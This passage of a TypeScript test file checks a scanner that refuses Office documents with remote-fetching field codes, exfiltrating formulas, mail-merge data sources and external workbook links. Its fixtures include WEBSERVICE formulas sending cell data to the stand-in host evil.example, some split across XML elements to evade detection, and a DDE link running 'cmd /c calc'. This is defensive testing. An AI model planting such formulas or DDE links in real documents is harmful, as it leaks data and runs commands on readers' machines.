    // A field's code lies in the element its begin lies in: rejecting the element holding one field's end and the next one's begin must not leave code behind.
    expect(check("docx", word(`${DEL(B)}${DEL(run(" PAGE ", "w:delInstrText"))}${DEL(S)}${DEL(E)}`))).toBe(MARKUP);
    expect(check("docx", word(`${INS(`${B}${run(" REF a ")}${S}`)}${INS(`${E}${B}`)}${INS(`${run(PICTURE)}${S}${E}`)}`))).toBe(MARKUP);
    // Tracked changes nest at most 16 deep, and a long author costs linear work.
    expect(check("docx", word(`${"<w:ins w:id=\"1\" w:author=\"a\">".repeat(17)}${field(run(" PAGE "))}${"</w:ins>".repeat(17)}`))).toBe(MARKUP);
    const author = "a".repeat(100_000);
    expect(check("docx", word(`<w:ins w:id="1" w:author="${author}">${B}${run(" PAGE ")}${S}</w:ins>${`<w:ins w:id="2" w:author="${author}"><w:r><w:t>x</w:t></w:r></w:ins>`.repeat(20)}<w:ins w:id="3" w:author="${author}">${E}</w:ins>`))).toBeUndefined();
    expect(check("docx", word(`${INS(`${B}${run(' HYPERLINK "https://a.example/" ')}${S}`)}${INS(`<w:r><w:t>a</w:t></w:r>${E}`)}`))).toBeUndefined();
    expect(check("docx", word(`${INS(`${B}${run(' HYPERLINK "https://a.example/" ')}`)}${INS(`${S}<w:r><w:t>a</w:t></w:r>${E}`)}`))).toBe(MARKUP);
    // A mark or code in another tracked change, or none.
    expect(check("docx", word(`${INS(`${B}${run(" REF a ")}`)}${INS(run(PICTURE), "b")}${S}${E}`))).toBe(MARKUP);
    expect(check("docx", word(`${INS(B)}${run(PICTURE)}${S}${E}`))).toBe(MARKUP);
    // Rejecting one element of a same-author change must not leave part of a code: a field's code lies in one tracked-change element.
    expect(check("docx", word(`${INS(B)}${INS(run(" REF a "))}${INS(`${run(PICTURE)}${S}${E}`)}`))).toBe(MARKUP);
    // The key covers every enclosing change, and a change names its author and date once.
    expect(check("docx", word(`${INS(`${B}${run(" REF a ")}`)}${DEL(INS(`${S}${E}`))}`))).toBe(MARKUP);
    expect(check("docx", word(`<w:ins w:id="1" w:author="a" zz:author="b">${field(run(" PAGE "))}</w:ins>`))).toBe("docx has an element naming one attribute twice");
    // A bound content control's content is replaced on open; a deleted table row's cells are dropped on accept.
    const bound = (inner: string): string => `<w:sdt><w:sdtPr><w:dataBinding w:xpath="/a" w:storeItemID="{0}"/><w:text/></w:sdtPr><w:sdtContent>${inner}</w:sdtContent></w:sdt>`;
    expect(check("docx", word(`${B}${bound(run(" REF a "))}${run(PICTURE)}${S}${E}`))).toBe(MARKUP);
    expect(check("docx", word(`${B}${run(" REF a ")}${S}${bound(`${E}${B}${run(" REF b ")}`)}${run(PICTURE)}${S}${E}`))).toBe(MARKUP);
    expect(check("docx", word(bound(field(run(" PAGE ")))))).toBeUndefined();
    const row = `<w:tbl><w:tr><w:trPr><w:del w:id="1" w:author="a"/></w:trPr><w:tc><w:p>${run(" REF a ")}</w:p></w:tc></w:tr></w:tbl>`;
    expect(check("docx", docx(`<w:document ${W}><w:body><w:p>${B}</w:p>${row}<w:p>${run(PICTURE)}${S}${E}</w:p></w:body></w:document>`))).toBe(MARKUP);
    // `w` names one WordprocessingML namespace throughout a part.
    const strict = "http://purl.oclc.org/ooxml/wordprocessingml/main";
    expect(check("docx", word(`${B}<w:r xmlns:w="${strict}"><w:instrText> REF a </w:instrText></w:r>${run(PICTURE)}${S}${E}`, `${MC} xmlns:s="${strict}"`))).toBe(MARKUP);
    expect(check("docx", docx(`<w:document xmlns:w="${strict}"><w:body><w:p>${field(run(" PAGE "))}</w:p></w:body></w:document>`))).toBeUndefined();
  });

  it("TASK-028 AC-2 (PRD-001.R65): a field mark's type is begin, separate or end, spelled exactly", () => {
    // A reader may skip another spelling, so the check would end a field the reader keeps open.
    for (const kind of ["END", " end ", "Separate", "stop", ""]) {
      expect(check("docx", word(`${B}${run(" PAGE ")}${mark(kind)}`)), kind).toBe(MARKUP);
    }
    expect(check("docx", word(`${B}${run(" PAGE ")}<w:r><w:fldChar/></w:r>${E}`))).toBe(MARKUP);
    expect(check("docx", word(field(run(" PAGE "))))).toBeUndefined();
  });

  it("TASK-028 AC-2 (PRD-001.R65): field code is text alone from one kind of w: element, w names WordprocessingML exactly, and elements nest", () => {
    expect(check("docx", word(field(`<w:r><w:instrText><zz:x/>${PICTURE}</w:instrText></w:r>`)))).toBe(MARKUP);
    expect(check("docx", word(field(run(" REF a ", "zz:instrText"), run(PICTURE))))).toBe(MARKUP);
    expect(check("docx", word(field(run(" REF a ", "w:delInstrText"), run(PICTURE))))).toBe(MARKUP);
    expect(check("docx", word(field(run(PICTURE, "w:delInstrText"))))).toBe(`docx ${REMOTE}`);
    expect(check("docx", word(field(run(" PAGE ", "w:delInstrText"))))).toBeUndefined();
    expect(check("docx", docx(`<w:document xmlns:w="urn:zz"><w:body><w:p>${field(run(" PAGE "))}</w:p></w:body></w:document>`))).toBe(MARKUP);
    expect(check("docx", word(`<zz:x xmlns:w="urn:zz">${field(run(" PAGE "))}</zz:x>`))).toBe(MARKUP);
    expect(check("docx", word(`<w:r xmlns:w=" ${WNS}">${run(" PAGE ")}</w:r>`))).toBe(MARKUP);
    expect(check("docx", word(`<instrText xmlns="${WNS}"> PAGE </instrText>`))).toBe(MARKUP);
    // Element and attribute names are case-sensitive: Word ignores any other spelling, so the check does not read one.
    expect(check("docx", word(field("<w:r><w:INSTRTEXT> REF a </w:INSTRTEXT></w:r>", run(PICTURE))))).toBe(MARKUP);
    expect(check("docx", word(`${B}${run(" REF a ")}<w:r><w:fldChar w:FldCharType="end"/></w:r>${run(PICTURE)}${S}${E}`))).toBe(MARKUP);
    expect(check("docx", word('<w:fldSimple w:INSTR=" PAGE "/>'))).toBe(MARKUP);
    // The spelling is read from the attribute names, not the tag's text: a decoy inside another attribute's value does not pass.
    expect(check("docx", word(`${B}${run(" REF a ")}<w:r><w:fldChar zz:x=" w:fldCharType=" W:FLDCHARTYPE="end"/></w:r>${run(PICTURE)}${S}${E}`))).toBe(MARKUP);
    expect(check("docx", word(`<w:ins w:id="1" w:AUTHOR="a">${field(run(" PAGE "))}</w:ins>`))).toBe(MARKUP);
    expect(check("docx", word(`${B}<w:INS w:id="1" w:author="a">${run(" REF a ")}</w:INS>${run(PICTURE)}${S}${E}`))).toBe(MARKUP);
    expect(check("docx", word(field(`<W:r><w:instrText> REF a </w:instrText></W:r>`, run(PICTURE))))).toBe(MARKUP);
    expect(check("docx", word(`<mc:AlternateContent><mc:Choice Requires="zz"></mc:Fallback>${field(run(PICTURE))}</mc:Choice></mc:AlternateContent>`))).toBe(UNREADABLE);
    expect(check("docx", docx(`<w:document ${W}><w:body>`))).toBe(UNREADABLE);
    expect(check("docx", docx(`<w:document ${W}/><w:x/>`))).toBe(UNREADABLE);
    // A legacy VML part, which Office writes loosely, need not nest but holds no field.
    const vml = (data: string): Buffer => docx(`<w:document ${W}/>`, [{ name: "word/drawings/vmlDrawing1.vml", data }], ['<Default Extension="vml" ContentType="application/vnd.openxmlformats-officedocument.vmlDrawing"/>']);
    expect(check("docx", vml("<xml><font>Button<br> two</font></xml>"))).toBeUndefined();
    expect(check("docx", vml(`<xml ${W}><w:fldSimple w:instr=" PAGE "/></xml>`))).toBe(MARKUP);
  });

  const SHEET = "http://schemas.openxmlformats.org/spreadsheetml/2006/main";
  const FORMULA = "xlsx has a formula that fetches, runs or links outside the file";
  const FORMULA_MARKUP = "xlsx has a formula holding markup the check cannot read";
  const WORKBOOK = "links external workbooks";
  const sheet = (inner: string, root = ""): Buffer => xlsx([{ name: "xl/worksheets/sheet1.xml", data: `<worksheet xmlns="${SHEET}" ${root}>${inner}</worksheet>` }]);
  const cell = (formula: string, root = ""): Buffer => sheet(`<sheetData><row r="1"><c r="A1"><f>${formula}</f><v>0</v></c></row></sheetData>`, root);

  it("TASK-028 AC-3 (PRD-001.R65): a formula element holds text or elements, never both", () => {
    for (const formula of ['1+<zz:x/>WEBSERVICE("http://evil.example/"&amp;A1)', 'WEB<zz:x/>SERVICE("http://evil.example/")', '<zz:x/>WEBSERVICE("http://evil.example/")', '<zz:x/> <zz:y/>WEBSERVICE("http://evil.example/")']) {
      expect(check("xlsx", cell(formula, MC)), formula).toBe(FORMULA_MARKUP);
    }
    // An equation's fraction and an Excel 2010 validation list hold elements alone; each child is checked by its own name.
    const fraction = '<m:f><m:fPr><m:type m:val="bar"/></m:fPr><m:num><m:r><m:t>1</m:t></m:r></m:num><m:den><m:r><m:t>2</m:t></m:r></m:den></m:f>';
    expect(check("docx", docx(`<w:document ${W} xmlns:m="urn:m"><w:body><w:p><m:oMath>${fraction}</m:oMath></w:p></w:body></w:document>`))).toBeUndefined();
    const validation = (list: string): Buffer =>
      sheet(`<extLst><ext><x14:dataValidations xmlns:x14="urn:x14" xmlns:xm="urn:xm"><x14:dataValidation type="list"><x14:formula1>${list}</x14:formula1><xm:sqref>A1</xm:sqref></x14:dataValidation></x14:dataValidations></ext></extLst>`);
    expect(check("xlsx", validation("<xm:f>Lists!$A$1:$A$5</xm:f>"))).toBeUndefined();
    expect(check("xlsx", validation('<xm:f>WEBSERVICE("http://evil.example/")</xm:f>'))).toBe(FORMULA);
    expect(check("xlsx", validation('<xm:f>Lists!A1</xm:f>WEBSERVICE("http://evil.example/")'))).toBe(FORMULA_MARKUP);
    // The text of an element-only formula's descendants, joined, is checked too.
    const unwrapped = ['<zz:x>WEBSERVICE("http://evil.example/"&amp;A1)</zz:x>', '<zz:x>WEB</zz:x><zz:x>SERVICE("http://evil.example/")</zz:x>', '<mc:AlternateContent><mc:Choice Requires="zz"><zz:x/></mc:Choice><mc:Fallback>WEBSERVICE("http://evil.example/"&amp;A1)</mc:Fallback></mc:AlternateContent>'];
    unwrapped.push('<zz:f>WEB</zz:f><zz:x>SERVICE("http://evil.example/")</zz:x>', '<zz:f><zz:x>WEB</zz:x></zz:f><zz:y>SERVICE("http://evil.example/")</zz:y>');
    // Quotes that pair only across pieces hide nothing: each piece is checked alone, and the joined text as written.
    unwrapped.push('<zz:a>"</zz:a><zz:b>WEB</zz:b><zz:c>SERVICE("http://evil.example/")</zz:c><zz:d>"</zz:d>', '<zz:a>"x</zz:a><zz:b>"&amp;WEBSERVICE("http://evil.example/")&amp;"</zz:b><zz:c>"</zz:c>');
    for (const formula of unwrapped) expect(check("xlsx", cell(formula, `${MC} mc:ProcessContent="zz:x"`)), formula).toBe(FORMULA);
  });

  it("TASK-028 AC-4 (PRD-001.R65): a Word mail merge, whose data source sits in attribute values, refuses", () => {
    const settings = (inner: string): Buffer => docx("<w:document/>", [{ name: "word/settings.xml", data: `<w:settings ${W}><w:mailMerge>${inner}</w:mailMerge></w:settings>` }]);
    for (const inner of ['<w:odso><w:udl w:val="Provider=SQLOLEDB;Data Source=example.com"/></w:odso>', '<w:connectString w:val="DSN=x"/><w:query w:val="SELECT * FROM t"/>', ""]) {
      expect(check("docx", settings(inner)), inner).toBe("docx connects to external data");
    }
  });

  it("TASK-028 AC-3 (PRD-001.R65): text joined into enclosing formulas is read again at most four times the part's length", () => {
    // Each nesting level reads its children's text again; past the budget the formula refuses, so nesting costs linear work.
    const nested = (depth: number): Buffer => cell(`${"<zz:f>".repeat(depth)}<zz:x>${"1".repeat(100_000)}</zz:x>${"</zz:f>".repeat(depth)}`, `${MC} mc:ProcessContent="zz:x"`);
    expect(check("xlsx", nested(2))).toBeUndefined();
    expect(check("xlsx", nested(8))).toBe(FORMULA_MARKUP);
  });

  it("TASK-028 AC-4 (PRD-001.R65): a formula naming another workbook, and a workbook link part, refuse", () => {
    const refused = [
      "'\\\\host\\share\\[b.xlsx]Sheet1'!A1",
      "'http://evil.example/[b.xlsx]Sheet1'!A1",
      "'C:\\x\\[b.xlsx]S' !A1",
      "[1]Sheet1!A1",
      "SUM([1]Sheet1!A1:A3)",
      "[1]!Total",
      "[b.xlsx]Sheet1!A1",
      "[1]Sheet1:Sheet3!A1",
      "SUM([b.xlsx]Sheet1:Sheet3!A1)",
      "[1]शीट1!A1",
      "[1]'My Sheet'!A1",
      'Table1[a"b\'[c]+[1]Sheet1!A1+Table1[d"e]',
      "'b.xlsx'!Total",
      "b.xlsx!Total",
      `'${"a".repeat(300)}'!A1`,
      "'b.txt'!Total",
      "b.slk!Total",
      `${"a".repeat(300)}.xlsx!Total`,
      "[1]Sheet1![x]",
    ];
    for (const formula of refused) expect(check("xlsx", cell(formula)), formula).toBe(FORMULA);
    const passed = [
      "Table1[[#This Row],[Price]]*2",
      "[@Price]*[@Qty]",
      "SUM(Table1[Price])",
      "SUM(Table1[It's a/b])",
      "'My Sheet'!A1",
      "'Q1 ''24'!B2+Sheet2!A1",
      "SUM('Jan 2024:Mar 2024'!A1)",
      'IF(A1="[x]",1,2)',
    ];
    for (const formula of passed) expect(check("xlsx", cell(formula)), formula).toBeUndefined();
    // Prose with an apostrophe in a `val` or `value` attribute is no sheet name; OpenFormula's `!` is intersection.
    expect(check("xlsx", sheet(`<autoFilter ref="A1:A9"><filterColumn colId="0"><filters><filter val="O'Brien/Smith"/></filters></filterColumn></autoFilter>`))).toBeUndefined();
    expect(check("docx", docx(`<w:document ${W}><w:body><w:sdt><w:sdtPr><w:alias w:val="Client's name / address"/></w:sdtPr></w:sdt></w:body></w:document>`))).toBeUndefined();
    expect(check("ods", odf("application/vnd.oasis.opendocument.spreadsheet", [{ name: "styles.xml", data: '<office:document-styles><table:table-cell table:formula="of:=[.A1:.C4]![.B1:.B5]"/></office:document-styles>' }]))).toBeUndefined();
    expect(check("xlsx", xlsx([{ name: "xl/misc/e1.xml", data: '<externalLink><ddeLink ddeService="cmd" ddeTopic="/c calc"/></externalLink>' }]))).toContain(WORKBOOK);
    expect(check("xlsx", xlsx([{ name: "xl/misc/e1.xml", data: "<externalLink><externalBook/></externalLink>" }]))).toContain(WORKBOOK);
    expect(check("xlsx", xlsx([rels("xl/_rels/workbook.xml.rels", `<Relationship Id="rId1" Type="${R}/externalLink" Target="misc/e1.xml"/>`), { name: "xl/misc/e1.xml", data: "<externalLink/>" }]))).toContain(WORKBOOK);
  });
});
